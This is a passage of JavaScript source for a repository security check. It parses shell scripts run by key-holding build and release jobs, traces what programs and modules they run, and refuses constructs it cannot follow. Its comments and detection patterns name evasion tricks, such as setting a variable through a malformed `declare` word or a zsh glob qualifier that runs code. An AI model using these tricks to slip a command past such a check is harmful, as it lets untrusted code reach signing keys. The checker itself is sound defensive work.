 * `${` start anything (`$'` and `$"` are plain there); no quote inside `${ … }` (bash opens one in `"${x#'}"`, zsh
 * does not); `(( … ))` and `$(( … ))` only as plain arithmetic, whose parentheses close as `))`, with no quote, `;`,
 * backquote or `$(` in it (otherwise bash and zsh read two subshells); no backquote and no `$[ … ]`, whose escapes and
 * contents this reader does not follow. With `sh`, for code sh runs, which on Ubuntu is dash: no `(( … ))`, which dash
 * runs as two subshells, and no `$'…'`. */
function readShell(code, { sh = false } = {}) {
	const units = [];
	const comments = [];
	const fail = (at, why) => {
		throw Object.assign(new Error(why), { at });
	};
	const single = i => {
		const end = code.indexOf("'", i);
		if (end < 0) fail(i - 1, 'a quote that is never closed');
		return end + 1;
	};
	const escaped = (i, close) => {
		const open = i - 1;
		while (i < code.length && code[i] !== close) i += code[i] === '\\' ? 2 : 1;
		if (i >= code.length) fail(open, `a ${close} that is never closed`);
		return i + 1;
	};
	// At a `$` or a backquote inside double quotes or a here-document's text, where only `$(` and `${` start anything.
	function inQuotes(i) {
		if (code[i] === '$' && (code[i + 1] === '(' || code[i + 1] === '{' || code[i + 1] === '[')) return dollar(i);
		if (code[i] === '`') return dollar(i);
		return i + 1;
	}
	function double(i) {
		const open = i - 1;
		while (i < code.length && code[i] !== '"') {
			if (code[i] === '\\') i += 2;
			else if (code[i] === '$' || code[i] === '`') i = inQuotes(i);
			else i++;
		}
		if (i >= code.length) fail(open, 'a quote that is never closed');
		return i + 1;
	}
	// Past `(( … ))` or `$(( … ))`, from just after its `((`: plain arithmetic only.
	function arithmetic(i) {
		const open = i - 2;
		const refuse = () => fail(open, 'a (( … )) or $(( … )) that is not plain arithmetic (its parentheses not closing as )), or a quote, a ;, a backquote or a $( in it), which bash and zsh can read as subshells: write the arithmetic plainly, and a command outside it');
		for (let depth = 0; i < code.length; i++) {
			const c = code[i];
			if (`'"\`;\\`.includes(c) || (c === '$' && code[i + 1] === '(')) refuse();
			if (c === '(') depth++;
			else if (c === ')' && depth > 0) depth--;
			else if (c === ')') {
				if (code[i + 1] !== ')') refuse();
				return i + 2;
			}
		}
		fail(open, 'an arithmetic expression that is never closed');
	}
	function brace(i) {
		const open = i - 2;
		let depth = 1;
		while (i < code.length) {
			const c = code[i];
			if (c === '\\') i += 2;
			else if (c === "'" || c === '"') fail(i, 'a quote inside ${ … }, which bash and zsh read differently inside double quotes: give the value a variable of its own');
			else if (c === '$' || c === '`') i = inQuotes(i);
			else {
				if (c === '{') depth++;
				if (c === '}' && --depth === 0) return i + 1;
				i++;
			}
		}
		fail(open, 'a ${ that is never closed');
	}
	// At a `$` or a backtick: past the expansion it starts.
	function dollar(i) {
		if (code[i] === '`') fail(i, 'a backquote (`…`), whose escapes inside this check does not follow as the shell does: write $( … )');
		if (code.startsWith('$((', i)) return arithmetic(i + 3);
		if (code.startsWith('$(', i)) return unit(i + 2, ')');
		if (code.startsWith('${', i)) return brace(i + 2);
		if (code.startsWith("$'", i)) {
			if (sh) fail(i, "a $'…' in code sh runs, which dash may read as $ and a quote: write the text in plain quotes");
			return escaped(i + 2, "'");
		}
		if (code.startsWith('$"', i)) return double(i + 2);
		if (code.startsWith('$[', i)) fail(i, 'a $[ … ], an old arithmetic whose contents this check does not follow: write $(( … ))');
		return i + 1;
	}
	function word(i, limit) {
		const start = i;
		while (i < limit) {
			const c = code[i];
			if (/[\s;&|()<>]/.test(c)) {
				// An array's elements, after `name=(`: words, not a command.
				if (c === '(' && /^[A-Za-z_]\w*(\[[^\]]*\])?\+?=$/.test(code.slice(start, i))) {
					i = unit(i + 1, ')', limit, true);
					continue;
				}
				break;
			}
			if (c === '\\') i += 2;
			else if (c === "'") i = single(i + 1);
			else if (c === '"') i = double(i + 1);
			else if (c === '$' || c === '`') i = dollar(i);
			else i++;
		}
		return Math.min(i, limit);
	}
	function hereDocument({ redirect, delimiter, quoted, strip }, i, limit) {
		const start = i;
		while (i < limit) {
			let end = code.indexOf('\n', i);
			if (end < 0 || end > limit) end = limit;
			const line = code.slice(i, end);
			if ((strip ? line.replace(/^\t+/, '') : line) === delimiter) {
				redirect.document = { text: code.slice(start, i), quoted };
				// An unquoted here-document's substitutions are run as the shell reads it.
				for (let j = start; j < i; ) {
					if (quoted) break;
					if (code[j] === '\\') j += 2;
					else if (code[j] === '$' || code[j] === '`') j = inQuotes(j);
					else j++;
				}
				return Math.min(end + 1, limit);
			}
			i = end + 1;
		}
		fail(redirect.at, `a here-document that never reaches its ${delimiter}`);
	}
	function unit(start, closer, limit = code.length, data = false) {
		const tokens = [];
		units.push({ tokens, data });
		const documents = [];
		let depth = 0;
		let i = start;
		while (i < limit) {
			const c = code[i];
			if (c === ' ' || c === '\t' || c === '\r') {
				i++;
				continue;
			}
			if (c === '\\' && code[i + 1] === '\n') {
				i += 2;
				continue;
			}
			if (c === '\n') {
				tokens.push({ type: 'separator', text: '\n', at: i });
				i++;
				for (const document of documents.splice(0)) i = hereDocument(document, i, limit);
				continue;
			}
			if (c === '#') {
				comments.push(i);
				while (i < limit && code[i] !== '\n') i++;
				continue;
			}
			if (c === ')' && closer === ')' && depth === 0) return i + 1;
			const at = i;
			if (code.startsWith('((', i)) {
				if (sh) fail(i, 'a (( … )) in code sh runs, which dash runs as two subshells: write [ … ] or $(( … ))');
				i = arithmetic(i + 2);
				tokens.push({ type: 'arithmetic', text: code.slice(at, i), at });
				continue;
			}
			if ((c === '<' || c === '>') && code[i + 1] === '(') {
				i = unit(i + 2, ')');
				tokens.push({ type: 'word', text: code.slice(at, i), at });
				continue;
			}
			// The descriptor before a redirection, as in 2>&1.
			const descriptor = /^\d+(?=[<>])/.exec(code.slice(i, i + 12));
			if (descriptor) i += descriptor[0].length;
			const op = SHELL_OPERATORS.find(o => code.startsWith(o, i));
			if (op) {
				i += op.length;
				if (!REDIRECTS.has(op)) {
					if (op === '(') depth++;
					if (op === ')') depth--;
					tokens.push({ type: 'separator', text: op, at });
					continue;
				}
				const redirect = { type: 'redirect', text: op, at };
				tokens.push(redirect);
				if (op === '<<' || op === '<<-') {
					while (code[i] === ' ' || code[i] === '\t') i++;
					const from = i;
					i = word(i, limit);
					const raw = code.slice(from, i);
					tokens.push({ type: 'word', text: raw, at: from });
					documents.push({ redirect, delimiter: raw.replace(/["'\\]/g, ''), quoted: /["'\\]/.test(raw), strip: op === '<<-' });
				}
				continue;
			}
			i = word(i, limit);
			if (i === at) fail(at, `a character this reader does not follow: ${c}`);
			const text = code.slice(at, i);
			// #1136: what this reader would read as something else, refused rather than guessed. A case's patterns end in
			// `)`, which inside `$( … )` it would take for the substitution's end.
			// A case after a keyword that starts a list (`then case`, `do case`, `{ case`) too (#1160).
			if (closer === ')' && !data && text === 'case' && (tokens.length === 0 || tokens.at(-1).type === 'separator' || PREFIX_WORDS.has(tokens.at(-1).text))) {
				fail(at, 'a case inside $( … ) or <( … ), whose patterns this reader would take for its end: put the case in a function and call that inside $( … )');
			}
			// A `(` right after a word, as in a function's `name()`, is otherwise a zsh glob qualifier (`*(e:…:)` runs code),
			// an extended glob (`@(a|b)`, `!(x)`) or zsh's `=( … )`, which this reader would take for a subshell. Among an
			// array's elements too, where no function is written (#1160): zsh runs a qualifier's code there as anywhere.
			if (code[i] === '(' && (data || !/^\(\s*\)/.test(code.slice(i, i + 16)))) {
				fail(i, `a ( right after ${text}: a zsh glob qualifier, an extended glob or zsh's =( … ), which this reader cannot read: name the files outright, or test them in an if`);
			}
			tokens.push({ type: 'word', text, at });
		}
		if (closer) fail(start, 'a substitution that is never closed');
		if (documents.length) fail(documents[0].redirect.at, `a here-document that never reaches its ${documents[0].delimiter}`);
		return i;
	}
	unit(0, null);
	return Object.assign(units, { comments });
}

/** The folders a script may run a program from by its absolute path: the system's own, which a job does not make. */
const SYSTEM_FOLDERS = ['/bin/', '/sbin/', '/usr/bin/', '/usr/sbin/', '/usr/libexec/', '/System/Library/'];
/** Folders inside those that macOS firmlinks to the writable data volume (/usr/share/firmlinks), not the system's own:
 * matched in any letter case, as macOS's file system is (#1136). `/System/Volumes/Data`, the data volume, is not under
 * SYSTEM_FOLDERS at all. */
const DATA_FOLDERS = [
	'/usr/libexec/cups/', '/System/Library/Caches/', '/System/Library/Assets/', '/System/Library/PreinstalledAssets/', '/System/Library/AssetsV2/',
	'/System/Library/PreinstalledAssetsV2/', '/System/Library/CoreServices/CoreTypes.bundle/Contents/Library/', '/System/Library/Speech/',
].map(folder => folder.toLowerCase());
/** Whether a program at the absolute path `name` is the system's own. */
const systemProgram = name => {
	const path = posix.normalize(name);
	return SYSTEM_FOLDERS.some(folder => path.startsWith(folder)) && !DATA_FOLDERS.some(folder => `${path.toLowerCase()}/`.startsWith(folder));
};

/** Commands that change the shell's folder. */
const CHANGES_FOLDER = new Set(['cd', 'pushd', 'popd', 'chdir', 'source']);

/** Where each function of shell code is written, as [from, to, name], offsets of the code from its name to the end of its
 * body (`f() { … }`, `function f { … }`, a body in parentheses too). A body this reading cannot find the end of runs to
 * the end of the code. */
function functionBodies(units) {
	const bodies = [];
	for (const { tokens, data } of units) {
		if (data) continue;
		for (let i = 0; i < tokens.length; i++) {
			const t = tokens[i];
			let j;
			let name = t.text;
			if (t.type === 'word' && t.text === 'function' && tokens[i + 1]?.type === 'word') {
				name = tokens[i + 1].text;
				j = i + 2;
				if (tokens[j]?.text === '(' && tokens[j + 1]?.text === ')') j += 2;
			} else if (t.type === 'word' && tokens[i + 1]?.type === 'separator' && tokens[i + 1].text === '(' && tokens[i + 2]?.type === 'separator' && tokens[i + 2].text === ')') {
				j = i + 3;
			} else continue;
			while (tokens[j]?.type === 'separator' && tokens[j].text === '\n') j++;
			const open = tokens[j]?.text;
			const close = { '{': '}', '(': ')' }[open];
			let to = Infinity;
			if (close) {
				for (let depth = 0; j < tokens.length; j++) {
					if (tokens[j].text === open) depth++;
					else if (tokens[j].text === close && --depth === 0) {
						to = tokens[j].at;
						break;
					}
				}
			}
			bodies.push([t.at, to, name]);
		}
	}
	return bodies;
}

// `time` is not among them: it is read as a command that runs the one after its options (`time -p ./x`), as WRAPPERS says.
const PREFIX_WORDS = new Set(['if', 'then', 'else', 'elif', 'fi', 'do', 'done', 'while', 'until', '{', '}', '!', 'coproc']);

/** The simple commands of a unit's tokens: each with its words and its redirections. Keywords, tests (`[[ … ]]`), the
 * patterns of a `case`, the list of a `for` and the name of a `function` are no command. */
function commandsOf(tokens) {
	const commands = [];
	let current = null;
	let cases = 0;
	let pattern = false;
	for (let i = 0; i < tokens.length; i++) {
		const t = tokens[i];
		if (t.type === 'separator') {
			if (/^(;;&?|;&)$/.test(t.text)) pattern = cases > 0;
			current = null;
			continue;
		}
		if (t.type === 'arithmetic') continue;
		if (t.type === 'redirect') {
			if (!current) commands.push((current = { words: [], redirects: [], at: t.at }));
			const target = tokens[i + 1]?.type === 'word' ? tokens[++i] : null;
			current.redirects.push({ op: t.text, target, document: t.document });
			continue;
		}
		if (!current) {
			if (t.text === 'esac') {
				cases = Math.max(0, cases - 1);
				pattern = false;
				continue;
			}
			if (pattern) {
				while (i < tokens.length && !(tokens[i].type === 'separator' && tokens[i].text === ')')) i++;
				pattern = false;
				continue;
			}
			if (t.text === '[[') {
				while (i < tokens.length && tokens[i].text !== ']]') i++;
				continue;
			}
			if (PREFIX_WORDS.has(t.text)) continue;
			if (t.text === 'case') {
				while (i < tokens.length && tokens[i].text !== 'in') i++;
				cases++;
				pattern = true;
				continue;
			}
			if (t.text === 'for' || t.text === 'select') {
				while (i + 1 < tokens.length && tokens[i + 1].type !== 'separator') i++;
				continue;
			}
			if (t.text === 'function') {
				i++;
				continue;
			}
			commands.push((current = { words: [], redirects: [], at: t.at }));
		}
		current.words.push(t);
	}
	return commands;
}

// The words that open and close a compound command where a command starts, and those that go inside one.
const OPENS = new Set(['if', 'while', 'until', 'for', 'select', 'case', '{']);
const CLOSES = new Set(['fi', 'done', 'esac', '}']);
const INSIDE = new Set(['then', 'else', 'elif', 'do', '!', 'coproc']);

/** Whether the command (or compound command) of `tokens`, a unit of `readShell`, whose first token is at `at` runs
 * whenever the code reaches its place: it starts a command at the top level of the code, in no compound command,
 * function or subshell, and what comes before it is a whole command, ended by `;` or a line's end, not `&&`, `||`, `|`
 * or `&` (#1186). With `nothingBefore`, no compound command may come before it either, closed or not: one could hold it
 * up for ever (`while true`). */
function runsAlways(tokens, at, nothingBefore = false) {
	const index = tokens.findIndex(t => t.at === at);
	if (index < 0 || tokens[index].type === 'separator') return false;
	const open = [];
	let first = true;
	for (let i = 0; i < index; i++) {
		const t = tokens[i];
		if (t.type === 'separator') {
			// A case's patterns end in `)`, and may start with `(`.
			if (t.text === '(' && open.at(-1) !== 'case') open.push('(');
			else if (t.text === ')' && open.at(-1) !== 'case' && open.pop() !== '(') return false;
			if ((t.text === '(' || t.text === ')') && nothingBefore) return false;
			first = true;
		} else if (t.type === 'redirect') {
			if (tokens[i + 1]?.type === 'word') i++;
		} else if (first && t.text === 'function') {
			// Its name, then a `{` that opens its body.
			i++;
			if (nothingBefore) return false;
		} else {
			if (first && OPENS.has(t.text)) {
				if (nothingBefore) return false;
				open.push(t.text);
			} else if (first && CLOSES.has(t.text)) {
				if (open.pop() === undefined) return false;
			} else if (first && INSIDE.has(t.text) && nothingBefore) return false;
			// A command starts after `then`, `do`, `!`, and after `if`, `while`, `until` and `{`; a word after `for` and `case`.
			first = first && (INSIDE.has(t.text) || ['if', 'while', 'until', '{'].includes(t.text));
		}
	}
	if (open.length) return false;
	let j = index - 1;
	while (j >= 0 && tokens[j].type === 'separator' && tokens[j].text === '\n') j--;
	if (j < 0) return true;
	// A subshell's `)` ends a command as a word does.
	return tokens[j].type === 'separator' && tokens[j].text !== ')' ? tokens[j].text === ';' : j < index - 1;
}

/** A shell word as the shell would pass it, with each `$NAME` or `${NAME}` put in that the check can resolve: a
 * variable the code gives exactly one value, which resolves in turn, or `$(command -v X)` (or `which`), which is X.
 * Null for anything else the shell works out only as it runs: a parameter, a variable given elsewhere or given two
 * values, any other expansion or substitution, a glob, `~`. In a script, `$self` gives its own folder, which
 * `$(dirname "$0")` and `${0%/*}` name, and in zsh `${0:A:h}` too; it comes back after SELF, as a path from the top of
 * the checkout. */
function resolveWord(text, vars, depth = 0, self = null) {
	if (depth > 8) return null;
	if (self) {
		// Where the shell has left the script's folder (`moved`, #1136), none is the folder written here, and only
		// `${0:A:h}`, absolute once expanded, is taken from a variable given it before.
	}
	// Worked out only where the shell expands them, outside single quotes, which keep `${0:A:h}` as typed (#1136).
	const forms = !self ? [] : self.moved ? (depth > 0 && self.zsh ? ['${0:A:h}'] : []) : ['$(dirname "$0")', '$(dirname $0)', '${0%/*}', ...(self.zsh ? ['${0:A:h}'] : [])];
	let out = '';
	let quoted = false;
	for (let i = 0; i < text.length; ) {
		const c = text[i];
		if (!quoted && c === "'") {
			const end = text.indexOf("'", i + 1);
			if (end < 0) return null;
			out += text.slice(i + 1, end);
			i = end + 1;
		} else if (c === '"') {
			quoted = !quoted;
			i++;
		} else if (c === '\\') {
			if (quoted && !'$`"\\\n'.includes(text[i + 1])) out += c;
			else i++;
			out += text[i] ?? '';
			i++;
		} else if (c === '$' && forms.some(form => text.startsWith(form, i))) {
			const form = forms.find(form => text.startsWith(form, i));
			out += `${SELF}${self.folder}`;
			i += form.length;
		} else if (c === '$') {
			const m = /^\$(?:\{([A-Za-z_]\w*)\}|([A-Za-z_]\w*))/.exec(text.slice(i));
			const found = m && lookup(m[1] ?? m[2], vars, depth, self);
			if (found == null) return null;
			out += found;
			i += m[0].length;
		} else if (c === '`' || (!quoted && '()<>'.includes(c))) return null;
		else if (!quoted && ('*?'.includes(c) || (c === '[' && text.includes(']', i)) || (c === '{' && text.includes('}', i)) || (c === '~' && i === 0))) {
			return null;
		} else {
			out += c;
			i++;
		}
	}
	// Only at the start: the folder stands for a path, never for part of a name.
	return quoted || out.indexOf(SELF) > 0 ? null : out;
}

// Marks a path that starts at the top of the checkout, not at the folder the command runs in.
const SELF = '\u0000';

/** A value a name was given some other way than by a plain assignment (`for`, `read`, …), which this check cannot
 * resolve (#1160). */
const SET_ELSEWHERE = '\u0001';

// While `follow` reads a word that names what runs: every name resolved for it (the security read of #1196).
let resolvedNames = null;

function lookup(name, vars, depth, self) {
	const values = vars.get(name);
	if (!values || values.size !== 1 || values.has(SET_ELSEWHERE)) return null;
	const [given] = values;
	const which = /^"?\$\(\s*(?:command\s+-v|which)\s+([\w.+-]+)\s*\)"?$/.exec(given);
	const found = which ? which[1] : resolveWord(given, vars, depth + 1, self);
	if (found !== null) resolvedNames?.push(name);
	return found;
}

const SHELLS = new Set(['bash', 'sh', 'zsh', 'dash', 'ksh']);
// The shells this reader is not held to, whose code it reads with `sh` (readShell).
const POSIX_SHELLS = new Set(['sh', 'dash', 'ksh']);
const INTERPRETERS = new Set(['python', 'python3', 'perl', 'ruby']);
const DECLARERS = new Set(['export', 'local', 'declare', 'typeset', 'readonly']);
/** Commands that run the command after their own options: what each takes a value after, what makes it run nothing,
 * and whether it takes NAME=value first. */
const WRAPPERS = {
	env: { values: ['-u', '--unset', '-C', '--chdir', '-P'], split: ['-S', '--split-string'], assignments: true },
	nice: { values: ['-n', '--adjustment'] },
	nohup: {},
	builtin: {},
	time: { values: [] },
	exec: { values: ['-a'] },
	command: { stop: ['-v', '-V'] },
	timeout: { values: ['-s', '--signal', '-k', '--kill-after'], operands: 1 },
	xargs: { values: ['-I', '-J', '-L', '-n', '-P', '-R', '-S', '-s', '-E', '-d', '-a', '--max-args', '--max-procs', '--delimiter', '--arg-file', '--max-lines', '--eof', '--replace'] },
	sudo: { values: ['-u', '-g', '-C', '-D', '-h', '-p', '-r', '-t', '-U', '-T'], assignments: true },
	caffeinate: { values: ['-t', '-w'] },
	arch: { values: ['-e'] },
	stdbuf: { values: ['-i', '-o', '-e'] },
};
const NODE_VALUES = new Set([
	'-r', '--require', '--import', '--loader', '--experimental-loader', '-e', '--eval', '-p', '--print', '--input-type', '-C',
	'--conditions', '--env-file', '--test-reporter', '--test-reporter-destination', '--title', '--watch-path', '--disable-warning',
]);

/** Programs a key-holding job runs by a path that is no file of the checkout, each only in the one script, written the
 * one way and resolving to the one path given here, and why it is not one of the repository's scripts. */
/** The variables that may name what a script runs (a command, a script, code, or git's words), by script: those used
 * today, each a name its author chose and no shell sets (the security read of #1196). One a shell sets by itself
 * (`REPLY`, after a `read` that names none; `OPTARG`, `PWD`, `MATCH`, `reply`, `_`…) could hold another value than the
 * plain assignment this check reads gave it, so any other name fails until it is added here, where a reviewer reads it;
 * and one no longer used fails too. Such a word is also written inside double quotes, where bash does not split it at
 * IFS. Both scripts are zsh's: a bash script put here is read without the skip `follow` makes for a declarer with `)`
 * after it, which only zsh stops at (#1217). */
const NAMED_BY_VARIABLES = { 'app/build.sh': ['NODE'], 'app/release.sh': ['SPARKLE_BIN'] };

/** What `follow` found named by a variable that NAMED_BY_VARIABLES does not hold. */
const namedFaults = followed => followed.named
	.filter(({ file, name }) => !(NAMED_BY_VARIABLES[file] ?? []).includes(name))
	.map(({ where, name }) => `${where}: runs what the variable ${name} names, which is not on NAMED_BY_VARIABLES: a name a shell sets by itself could hold another value than this check reads; run the program or the script by its name, or add the variable there in the same change`);

const OUTSIDE_PROGRAMS = [
	{ file: 'app/release.sh', word: '"$SPARKLE_BIN/sign_update"', path: '.build/artifacts/sparkle/Sparkle/bin/sign_update', why: "Sparkle's sign_update, which comes with its Swift package" },
];

// A module's relative imports, read anywhere in its text, strings included: one that names no file cannot be loaded, so
// Node stops before running anything of it, and following one that is only text costs nothing.
const IMPORTS = /\b(?:from|import|require)\s*\(?\s*(['"`])(\.{1,2}\/[^'"`\n$]+)\1/g;
// An import or require whose argument is not one string: what it loads cannot be read from the text.
const DYNAMIC = /\b(?:import|require)\s*\(\s*(?:(['"`])(?:(?!\1)[^\\$\n])*\1\s*[,)])?/g;
/** Dynamic imports this check cannot follow: each in one file, on the one line given whole, which must be there exactly
 * once, and why it may stay. A change to that line fails the test until it is read again. */
const DYNAMIC_EXCEPTIONS = [
	{
		path: 'app/check-release-build.mts',
		line: '["--input-type=module", "-e", `const { IPHONE_TEAM_ID } = await import(${JSON.stringify(devices)}); process.exit(IPHONE_TEAM_ID === (process.env.PI2_CHECK_TEAM || null) ? 0 : 3);`],',
		why: "the code of a child node that reads the packaged engine's own devices.ts, after the keys are gone",
	},
];
// What a module needs to start a program; one without any of it runs no package tool, whatever its strings say.
const STARTS_PROGRAMS = /\bchild_process\b|\bworker_threads\b|\bprocess\s*\.\s*(?:binding|_linkedBinding|dlopen|execve)\b/;
// Ways a module can reach a module, a binding or code by a name its text need not spell: refused in a followed module,
// so that `child_process` cannot be reached without being named (#1118).
const LOADS_BY_NAME = /\b(?:createRequire|getBuiltinModule|_load|_linkedBinding)\b|\bprocess\s*\.\s*(?:binding|dlopen)\b|\beval\s*\(|\bFunction\s*\(/;
// Line breaks YAML and other readers take besides LF.
const OTHER_BREAKS = /[\r\u0085\u2028\u2029]/;

/** Every script of the repository the given shell code runs, and every one those run in turn, as paths from the top of
 * the checkout, with how each is read: `shell`, `module` (and the modules it imports), `swift` or `other`. And every
 * way of running one this check cannot follow, each naming its file, line and command: a path in a variable it cannot
 * resolve, `eval`, a shell or interpreter reading its script from standard input (a here-document, a pipe), a script
 * that is no file of the checkout. `sources` are `{ file, code, cwd, line }`; `readScript` reads a path of the checkout
 * or gives null. */
function follow(sources, readScript) {
	// `git`: each git command run, with its words as the shell passes them (null where it cannot tell), for the job that
	// reads a file out of git's objects (#1160).
	// `programs`: each program or builtin run by its name, with its words as written, and `functions` each function the
	// scripts define, for the job that reads a file out of git's objects (#1186): each with the shell it is in (`scope`,
	// one for each script or code a shell is given), and where; a function whether it is defined at the top level.
	// `named`: each variable a word that names what runs was put together from (the security read of #1196).
	const state = { scripts: new Map(), entries: new Set(), imports: new Map(), faults: [], git: [], programs: [], functions: [], named: [] };
	let scopes = 0;
	for (const { file, code, cwd, line } of sources) shell(file, code, cwd, line, new Map(), null);
	return state;

	/** `self` is the script's own folder and whether zsh runs it, or null where `$0` names no script of the checkout. */
	function shell(file, code, cwd, firstLine, inherited, self, sh = false) {
		const lineAt = at => firstLine + (code.slice(0, at).match(/\n/g)?.length ?? 0);
		let units;
		try {
			units = readShell(code, { sh });
		} catch (error) {
			state.faults.push(`${file}:${lineAt(error.at ?? 0)}: this check cannot read the shell code here: ${error.message}`);
			return;
		}
		// Whether each command is in a substitution, a subshell of its own that cannot change this shell's folder.
		const commands = units.filter(unit => !unit.data).flatMap(unit => commandsOf(unit.tokens).map(c => Object.assign(c, { sub: unit !== units[0] })));
		const vars = new Map([...inherited].map(([name, values]) => [name, new Set(values)]));
		const assign = text => {
			const m = /^([A-Za-z_]\w*)(?:\[[^\]]*\])?\+?=([\s\S]*)$/.exec(text);
			if (m) (vars.get(m[1]) ?? vars.set(m[1], new Set()).get(m[1])).add(m[2]);
			return Boolean(m);
		};
		for (const c of commands) {
			let k = 0;
			while (k < c.words.length && assign(c.words[k].text)) k++;
			c.start = k;
			if (DECLARERS.has(c.words[k]?.text)) c.words.slice(k + 1).forEach(w => assign(w.text));
		}
		// Some other ways the code sets a name (#1160): `for`, `select`, `read`, `getopts`, `printf -v`, `mapfile`,
		// `readarray`, `${NAME=…}` and `${NAME:=…}`, a nameref and its target, a declarer's word that is no plain
		// assignment as written. Such a name has a value this check cannot resolve (SET_ELSEWHERE), so a command named by
		// it is refused even where a plain assignment gave it one value. Not a complete list, and nothing relies on it being
		// one: the header names ways it misses.
		const elsewhere = name => {
			if (typeof name === 'string' && /^[A-Za-z_]\w*$/.test(name)) (vars.get(name) ?? vars.set(name, new Set()).get(name)).add(SET_ELSEWHERE);
		};
		for (const { tokens, data } of units) {
			if (data) continue;
			tokens.forEach((t, i) => {
				const before = tokens[i - 1];
				if (t.type !== 'word' || !/^(?:for|select)$/.test(t.text) || (before && before.type !== 'separator' && !PREFIX_WORDS.has(before.text))) return;
				for (let j = i + 1; tokens[j]?.type === 'word' && !/^(?:in|do)$/.test(tokens[j].text); j++) elsewhere(tokens[j].text);
			});
		}
		for (const m of code.matchAll(/\$\{([A-Za-z_]\w*):?=/g)) elsewhere(m[1]);
		const ASSIGNMENT = /^([A-Za-z_]\w*)(?:\[[^\]]*\])?(?:\+?=([\s\S]*))?$/;
		for (const c of commands) {
			let argWords = c.words.slice(c.start);
			while (argWords.length && /^(?:builtin|command)$/.test(resolveWord(argWords[0].text, vars) ?? '')) argWords = argWords.slice(1);
			const command = argWords.length ? resolveWord(argWords[0].text, vars) : null;
			argWords = argWords.slice(1);
			const args = argWords.map(w => resolveWord(w.text, vars));
			if (command === 'read' || command === 'mapfile' || command === 'readarray') {
				const valued = command === 'read' ? ['-d', '-i', '-n', '-N', '-p', '-t', '-u'] : ['-d', '-n', '-O', '-s', '-u', '-C', '-c'];
				for (let i = 0; i < args.length; i++) {
					if (valued.includes(args[i])) i++;
					else if (args[i] === '-a') elsewhere(args[++i]);
					else if (!args[i]?.startsWith('-')) elsewhere(args[i]);
				}
			} else if (command === 'getopts') elsewhere(args[1]);
			else if (command === 'printf') {
				const v = args.findIndex(arg => arg?.startsWith('-v'));
				if (v >= 0) elsewhere(args[v] === '-v' ? args[v + 1] : args[v].slice(2));
			} else if (DECLARERS.has(command)) {
				const nameref = argWords.some(w => /^[-+][a-zA-Z]*n/.test(w.text));
				argWords.forEach((w, i) => {
					if (/^[-+]/.test(w.text)) return;
					// A plain name or assignment as written; or a word the shell passes as one though it is not one as written
					// (`"dry=x"`, `dry"=x"`), which `assign` did not count; or one this check cannot read, which could be any.
					const written = ASSIGNMENT.exec(w.text);
					const m = written ?? (args[i] === null ? null : ASSIGNMENT.exec(args[i]));
					if (!m) return elsewhere(null);
					if (!written) elsewhere(m[1]);
					if (nameref) {
						elsewhere(m[1]);
						if (m[2] !== undefined) elsewhere(resolveWord(m[2], vars));
					}
				});
			}
		}
		// Rather than list more ways (#1186): a name resolves only where the script gives it its value once, by a plain
		// assignment that is a command of its own and runs always (`runsAlways`: not on one branch, behind `&&` or in a
		// function), before anything reads it, and names it nowhere else, its comments aside: not in a setter of any kind
		// (`time read X`, `read -raX`, `vared X`, `wait -p X`), spelt in pieces or not, nor in a script that reads another
		// into itself (`.`, `source`), whose assignments are not followed back. Code a shell or a trap is given (`inherited`)
		// may read a name its caller gave, and name it nowhere else.
		const top = units[0].tokens;
		let spoken = '';
		let from = 0;
		for (const at of [...units.comments].sort((a, b) => a - b)) {
			if (at < from) continue;
			const end = code.indexOf('\n', at) < 0 ? code.length : code.indexOf('\n', at);
			spoken += code.slice(from, at) + ' '.repeat(end - at);
			from = end;
		}
		spoken += code.slice(from);
		// As the shell puts words together: no line continuations, quotes or backslashes, `$'…'` as `'…'`.
		const joined = spoken.replace(/\\\n/g, '').replace(/\$(?=['"])/g, '').replace(/["'\\]/g, '');
		const sources = commands.some(c => {
			const words = c.words.slice(c.start).map(w => w.text.replace(/["'\\]/g, ''));
			let i = 0;
			while (i < words.length && (Object.hasOwn(WRAPPERS, words[i]) || words[i].startsWith('-'))) i++;
			return words[i] === '.' || words[i] === 'source';
		});
		// A declarer that sets names by a pattern (zsh's `typeset -m 'NOD?=x'`, in any cluster of its options) or by a name it
		// puts together or matches (`typeset "${P}DE=x"`, `N*E=x`) can set any name without spelling it (the delta read of
		// #1196): a script with one resolves none. Looked for in the text as the shell puts it together, wherever the word
		// stands, so after any word before it (zsh's `noglob`, `nocorrect`) and inside any string, a trap's or `sh -c`'s
		// among them (the third read): the declarer as a word, then on the rest of its line an option cluster holding `m`,
		// a word with `=` whose name part is not a plain name, or a word without one that holds an expansion or a pattern
		// (`typeset "$@"` in a function whose caller gives it `-m`; `typeset -T NO"$x" nd`, which ties a name it puts
		// together to an array: the fourth read); or `alias` anywhere, since zsh expands an alias in a script. A declarer
		// word with `)`, `;`, `&` or `|` right after it has no words and sets nothing (build.sh's `echo local).$(date …)`),
		// but only in a script zsh runs, which stops the script at a declarer given such a word ("not valid in this
		// context"). bash reports the bad name and goes on to the next word, so there `declare ")" "${p}DE=./x"` sets NODE
		// (the last read of #1196): a script bash or sh runs, a step's code and code given to a shell with -c, whose `$0`
		// names no script, are read without the skip (#1217).
		const skip = self?.zsh === true ? '(?!\\s*[;&|)])' : '';
		const declarer = new RegExp(`(?<![\\w./-])(?:typeset|declare|local|export|readonly|integer|float|private)(?![\\w-])${skip}(.*)$`, 'g');
		const anyName = joined.split('\n').some(line => [...line.matchAll(declarer)].some(([, rest]) =>
			rest.split(/[\s;&|()]+/).some(word => /^[-+][a-zA-Z]*m/.test(word) || (word.includes('=') ? !/^[A-Za-z_]\w*(?:\[[^\]]*\])?$/.test(word.split('=')[0].replace(/\+$/, '')) : /[$*?[]/.test(word))),
		)) || /(?<![\w./-])alias(?![\w-])/.test(joined);
		const plainly = name => {
			if (sources || anyName) return false;
			let assignments = 0;
			// As a word of its own, or after the letters of an option (`-raX`, `-vX`).
			for (const m of joined.matchAll(new RegExp(`(?:(?<!\\w)|(?<=(?<![\\w-])-[A-Za-z]+))${name}(?!\\w)`, 'g'))) {
				const before = joined.slice(Math.max(0, m.index - 2), m.index);
				const after = joined[m.index + name.length];
				if (before.endsWith('$') || (before === '${' && after === '}')) continue;
				if (after === '=' || after === '[' || joined.startsWith('+=', m.index + name.length)) assignments++;
				else return false;
			}
			if (inherited.has(name)) return assignments === 0;
			// Not in a pipeline or in the background either, where it would set the name in a subshell of its own.
			const alone = c => !['|', '|&', '&'].includes(top[top.findIndex(t => t.at === c.at) + 1]?.text);
